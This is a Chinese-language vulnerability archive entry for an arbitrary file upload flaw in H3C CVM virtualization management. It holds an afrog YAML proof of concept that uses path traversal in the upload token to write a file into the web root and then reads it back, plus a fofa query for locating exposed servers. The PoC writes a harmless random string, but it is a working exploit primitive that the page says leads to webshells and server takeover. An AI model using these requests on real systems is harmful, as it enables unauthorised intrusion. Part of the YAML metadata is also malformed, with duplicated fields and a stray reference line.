---
title: 'h3c-cvm-fileupload: H3C CVM 前台任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C CVM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-cvm-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/4APDUMVzxLl9Pw9li1zmbgRZuIEoD8CxMSbE4qNPJ9x98VxGkOqgssszemmFFSqohtvtbQaLf6ZQO4RV4qF4qqsLg8NmlQOQ-hO0UHlZ23UYrMrQOg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/H3C/H3C-CVM-upload%E6%8E%A5%E5%8F%A3%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://github.com/hackoadmin/POC2/blob/main/H3C/H3C-CVM-fd%E6%8E%A5%E5%8F%A3%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://cn-sec.com/archives/3388132.html
- https://github.com/MY0723/2022-Hvv-POC/blob/main/H3C%20CVM%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.tutusec.com/788.html
- https://www.aqtd.com/nd.jsp?id=7779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
- https://cn-sec.com/archives/3386202.html
- https://github.com/tr0uble-mAker/POC-bomber/blob/main/pocs/redteam/h3c_cvm_fileupload_2022.py
---

# h3c-cvm-fileupload: H3C CVM 前台任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4APDUMVzxLl9Pw9li1zmbgRZuIEoD8CxMSbE4qNPJ9x98VxGkOqgssszemmFFSqohtvtbQaLf6ZQO4RV4qF4qqsLg8NmlQOQ-hO0UHlZ23UYrMrQOg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C CVM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C公司依托其强大的技术实力、产品与服务优势，以及深入人心的以客户为中心的理念，为企业数据中心IaaS云计算基础架构提供最优化的虚拟化与云业务运营解决方案。通过H3CCASCVM虚拟化管理系统实现数据中心虚拟化环境的中央管理控制，以简洁的管理界面，统一管理数据中心内所有的物理资源和虚拟资源，不仅能提高管理员的管控能力、简化日常例行工作，更可降低IT环境的复杂度和管理成本。H3CCVM存在任意文件上传漏洞，攻击者可以上传任意文件，获取webshell，控制服务器权限，读取敏感信息等。fofa: server="H3C-CVM"

## PoC

```yaml
id: h3c-cvm-fileupload

info:
  name: H3C CVM 前台任意文件上传漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    H3C公司依托其强大的技术实力、产品与服务优势，以及深入人心的以客户为中心的理念，为企业数据中心IaaS云计算基础架构提供最优化的虚拟化与云业务运营解决方案。通过H3CCASCVM虚拟化管理系统实现数据中心虚拟化环境的中央管理控制，以简洁的管理界面，统一管理数据中心内所有的物理资源和虚拟资源，不仅能提高管理员的管控能力、简化日常例行工作，更可降低IT环境的复杂度和管理成本。H3CCVM存在任意文件上传漏洞，攻击者可以上传任意文件，获取webshell，控制服务器权限，读取敏感信息等。
    fofa: server="H3C-CVM"
  tags: h3c,cvm,fileupload
  created: 2023/07/25

    - https://mp.weixin.qq.com/s/Oqo-8D6sQltVfq2RfbQdfw
  tags: h3c,cvm,fileupload
  created: 2023/07/25

set:
  baseurl: request.url
  r1: randomLowercase(8)
  r2: md5(r1)
rules:
  r0:
    request:
      method: POST
      path: /cas/fileUpload/upload?token=/../../../../../var/lib/tomcat8/webapps/cas/js/lib/buttons/{{r1}}.txt&name=222
      headers:
        Content-Range: "bytes 0-110/120"
        Referer: "{{baseurl}}/cas/login"
        Accept-Encoding: "gzip, deflate"
        Content-Type: ""
      body: "{{r2}}"
    expression: response.status == 200 && response.body.bcontains(b'message') && response.body.bcontains(b'success') && response.body.bcontains(b'true')
  r1:
    request:
      method: GET
      path: /cas/js/lib/buttons/{{r1}}.txt
      headers:
        Content-Range: "bytes 0-110/120"
        Referer: "{{baseurl}}/cas/login"
        Accept-Encoding: "gzip, deflate"
        Content-Type: ""
    expression: response.status == 200 && response.body.bcontains(bytes(r2))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_h3c-cvm-fileupload-h3c-cvm-前台任意文件上传漏洞.yaml`](../../pocs/2025/2025_h3c-cvm-fileupload-h3c-cvm-前台任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/h3c-cvm-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/H3C/H3C-CVM-upload%E6%8E%A5%E5%8F%A3%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://github.com/hackoadmin/POC2/blob/main/H3C/H3C-CVM-fd%E6%8E%A5%E5%8F%A3%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0.md
- https://cn-sec.com/archives/3388132.html
- https://github.com/MY0723/2022-Hvv-POC/blob/main/H3C%20CVM%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.tutusec.com/788.html
- https://www.aqtd.com/nd.jsp?id=7779
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/h3c-cvm-arbitrary-file-upload.yaml
- https://cn-sec.com/archives/3386202.html
- https://github.com/tr0uble-mAker/POC-bomber/blob/main/pocs/redteam/h3c_cvm_fileupload_2022.py
